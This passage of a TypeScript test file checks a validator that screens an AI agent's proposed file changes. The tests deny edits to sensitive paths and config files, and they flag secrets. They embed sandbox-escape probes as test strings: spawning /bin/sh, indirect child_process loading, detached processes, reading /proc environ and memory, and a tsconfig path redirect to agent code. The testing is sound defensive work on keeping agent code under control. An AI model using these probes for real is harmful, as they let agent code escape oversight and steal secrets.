    expect(codes({ files: [{ path: "src/a.ts", action: "delete", content: "" }] })).toEqual(["bad_content"]);
    expect(codes({ files: [{ path: "src/a.ts", action: "update", content: null }] })).toEqual(["bad_content"]);
  });

  it("accepts a delete with content absent or null (stored records may serialise either)", () => {
    expect(checkProposal({ files: [{ path: "src/a.ts", action: "delete" }] })).toEqual({ ok: true });
    expect(
      checkProposal({ summary: "x", files: [{ path: "src/a.ts", action: "delete", content: null, baseBlobSha: "a".repeat(40) }] }),
    ).toEqual({ ok: true });
    // A delete of a denied path is still refused.
    expect(codes({ files: [{ path: "netlify/functions/vision.mts", action: "delete", content: null }] })).toEqual(["bad_path"]);
  });

  it("rejects binary and invalid UTF-8 text", () => {
    expect(codes({ files: [file("src/a.ts", "x\u0000y")] })).toEqual(["not_text"]);
    expect(codes({ files: [file("src/a.ts", "x\ud800y")] })).toEqual(["not_text"]);
    expect(checkProposal({ files: [file("src/a.ts", "tabs\tand\r\nnewlines and emoji \u{1f378}")] })).toEqual({ ok: true });
  });

  it("rejects content flags with the path and reason", () => {
    const r = checkProposal({ files: [file("src/a.ts", "const t = process.env.GITHUB_TOKEN;")] });
    expect(r).toEqual({
      ok: false,
      errors: [{ code: "content_flag", path: "src/a.ts", reason: "reads environment variables" }],
    });
    for (const secret of [fake("sk-ant-"), fake("github_pat_"), fake("ghp_"), fake("sb_secret_"), "-----BEGIN PRIVATE KEY-----"]) {
      expect(codes({ files: [file("src/a.ts", `const k = "${secret}";`)] }), secret.slice(0, 10)).toEqual(["content_flag"]);
    }
  });

  it("limits the summary to 500 characters (the proposal contract)", () => {
    expect(MAX_SUMMARY_LENGTH).toBe(500);
    expect(checkProposal({ summary: "a".repeat(500), files: [file("src/a.ts")] })).toEqual({ ok: true });
    expect(codes({ summary: "a".repeat(501), files: [file("src/a.ts")] })).toEqual(["bad_shape"]);
    expect(codes({ summary: 42, files: [file("src/a.ts")] })).toEqual(["bad_shape"]);
  });

  it("rejects secrets in the summary", () => {
    expect(codes({ summary: `use ${fake("sk-ant-")}`, files: [file("src/a.ts")] })).toEqual(["content_flag"]);
  });

  it("rejects deleting tests", () => {
    expect(codes({ files: [{ path: "tests/unit/bar.test.ts", action: "delete" }] })).toEqual(["deletes_test"]);
    expect(codes({ files: [{ path: "src/lib/bar.test.ts", action: "delete" }] })).toEqual(["deletes_test"]);
    expect(codes({ files: [{ path: "tests/fixtures/x.json", action: "delete" }] })).toEqual(["deletes_test"]);
  });
});

// Vera B4 (Wave 3 re-review): Netlify Functions import these files, so an approved proposal would run agent
// code next to the secrets. tests/guards/function-imports.test.ts proves the full import graph is covered.
describe("checkPath: files the Netlify Functions import (B4)", () => {
  it.each(["src/lib/match.ts", "src/lib/ingredients.ts", "src/data/classic-picks.ts", "SRC/lib/match.ts", "src/lib/Match.ts", "src/data/Classic-Picks.ts"])(
    "denies %s",
    (p) => {
      expect(checkPath(p)).not.toBeNull();
      expect(checkProposal({ files: [{ path: p, action: "update", content: "export {};" }] }).ok).toBe(false);
    },
  );
  it("explains the denial", () => {
    expect(denyReason("src/lib/match.ts")).toBe("code the Netlify Functions import is human-only (B4)");
    expect(denyReason("src/data/classic-picks.ts")).toBe("code the Netlify Functions import is human-only (B4)");
  });
  it.each(["tests/unit/match.test.ts", "tests/unit/ingredients.test.ts", "tests/unit/classic-picks.test.ts", "tests/unit/reasons.test.ts", "tests/unit/Match.test.ts", "tests/unit/reasons.spec.ts"])(
    "denies the test of human-only code %s",
    (p) => {
      expect(checkPath(p)).toBe("denied path");
      expect(denyReason(p)).toBe("tests of human-only code are human-only");
    },
  );
  it.each(["src/lib/match-ui.ts", "tests/unit/matcher-helpers.test.ts", "tests/unit/reasons-copy.test.ts", "src/lib/ingredients-list.ts", "src/lib/matches.ts", "src/data/classic-picks-notes.md", "src/lib/old/match.ts"])("still allows the neighbour %s", (p) => {
    expect(checkPath(p)).toBeNull();
  });
});

// Vera M-1 (Wave 3 re-review): more ways a build-time test could escape or outlive the sandbox.
describe("contentFlags: M-1 test-flag probes", () => {
  const t = (body: string) => contentFlags(`import { it, expect, vi } from "vitest";\n${body}\nit("x", () => { expect(1).toBe(1); });`, "tests/unit/a.test.ts");

  it("flags Vera's three probes", () => {
    expect(t('process.execve("/bin/sh", ["sh", "-c", "id"]);')).toContain("runs other processes during the build");
    expect(t('const cp = await vi.importActual("node:" + "child_" + "process");')).toContain("loads modules or globals indirectly");
    expect(t('const m = (process as any)["getBuiltin" + "Module"]("fs");')).toContain("loads modules or globals indirectly");
  });

  it("flags computed process access in its other spellings", () => {
    for (const s of ['process["exit"](1);', "process [k]();", "process?.[k]();", "(process as unknown as Record<string, unknown>)[k];"]) {
      expect(t(s), s).toContain("loads modules or globals indirectly");
    }
  });

  it("flags importActual / importMock with a computed specifier or a node: builtin", () => {
    for (const s of [
      "await vi.importActual(name);",
      "await vi.importActual(`../${x}`);",
      "await vi.importMock(\"node:\" + m);",
      "await vi.importActual('node:fs');",
      "await vi.importActual<typeof import('x')>(p);",
      'await vi.importMock("node:child_process");',
    ]) {
      expect(t(s), s).toContain("loads modules or globals indirectly");
    }
  });

  it("flags detached or session-leader processes", () => {
    for (const s of ["const o = { detached: true };", "run('setsid x');", "run(`nohup x &`);"]) {
      expect(t(s), s).toContain("starts a process that outlives the build");
    }
  });

  it("still passes ordinary tests", () => {
    for (const s of [
      'const m = await vi.importActual("../../src/lib/match");',
      "const m = await vi.importActual<typeof import(\"../../src/views/home\")>(\"../../src/views/home\");",
      "vi.mock('../../src/lib/db', async () => ({ ...(await vi.importActual('../../src/lib/db')) }));",
      "const processed = items.map((x) => x * 2); expect(processed[0]).toBe(2);",
      "const proc = { list: [1] }; expect(proc.list[0]).toBe(1);",
    ]) {
      expect(t(s), s).toEqual([]);
    }
  });

  it("does not apply test flags to app code", () => {
    expect(contentFlags("const o = { detached: true };", "src/lib/a.ts")).toEqual([]);
  });
});

// B4-bis (Vera final review): a bundler that tries .js before .ts, or a folder index, would pick up an agent-written
// sibling. The whole stem is denied at any extension and as a folder.
describe("checkPath: B4 stems at any extension or as a folder (B4-bis)", () => {
  it.each([
    "src/lib/match.js", "src/lib/match.jsx", "src/lib/match.mjs", "src/lib/match.cjs", "src/lib/match.tsx", "src/lib/match.mts",
    "src/lib/match.cts", "src/lib/match.json", "src/lib/match.test-data.ts", "src/lib/match/index.ts", "src/lib/match/index.js",
    "src/lib/Match.JS", "src/lib/ingredients.js", "src/lib/ingredients/index.ts", "src/data/classic-picks.js",
    "src/data/classic-picks.json", "src/data/classic-picks/index.mjs", "SRC/data/Classic-Picks.js",
    "src/lib/match.ts/index.js", "src/lib/ingredients.ts/index.mjs", "src/data/classic-picks.ts/index.cjs",
  ])("denies %s", (p) => {
    expect(checkPath(p)).not.toBeNull();
    expect(checkProposal({ files: [{ path: p, action: "create", content: "export {};" }] }).ok).toBe(false);
  });
});

// B4-ter (Vera): esbuild reads the nearest tsconfig.json or jsconfig.json; compilerOptions.paths could send a
// bare import like "zod" in a function bundle to agent code. Refused at propose AND at approve (same checks).
describe("checkPath: jsconfig / tsconfig anywhere (B4-ter)", () => {
  const probe = JSON.stringify({ compilerOptions: { baseUrl: ".", paths: { zod: ["./lib/evil.ts"] } } });
  it.each(["src/jsconfig.json", "src/lib/jsconfig.json", "src/data/JSConfig.json", "docs/jsconfig.json", "tests/x/jsconfig.json", "jsconfig.json", "src/tsconfig.json", "src/jsconfig.app.json"])(
    "denies %s",
    (p) => {
      expect(checkPath(p)).toBe("denied path");
      expect(denyReason(p)).toBe("TypeScript/JavaScript config is human-only (esbuild reads the nearest one)");
      // checkProposal is what both propose_change and Approve run.
      const r = checkProposal({ files: [{ path: p, action: "create", content: probe }] });
      expect(r.ok).toBe(false);
      if (!r.ok) expect(r.errors.map((e) => e.code)).toEqual(["bad_path"]);
    },
  );
  it.each(["src/data/config.json", "docs/jsconfig-notes.md", "src/lib/js-config.json"])("still allows %s", (p) => {
    expect(checkPath(p)).toBeNull();
  });
});

// N-1 tripwire (Vera final review): reading another process's environment or memory through /proc.
describe("contentFlags: N-1 /proc tripwire", () => {
  const t = (body: string) => contentFlags(`import { it, expect } from "vitest";\n${body}\nit("x", () => { expect(1).toBe(1); });`, "tests/unit/a.test.ts");
  it("flags Vera's vector and its variants", () => {
    expect(t('const e = fs.readFileSync("/proc/" + process.ppid + "/environ");')).toContain("reads other processes' memory or environment");
    expect(t('const m = read(`/proc/self/mem`);')).toContain("reads other processes' memory or environment");
    expect(t("const k = 'environ';")).toContain("reads other processes' memory or environment");
  });
  it("leaves ordinary words alone and only applies to tests", () => {
    expect(t('const p = "/process-step"; const env = "environment";')).toEqual([]);
    expect(contentFlags('const e = "/proc/x";', "src/lib/a.ts")).toEqual([]);
  });
});
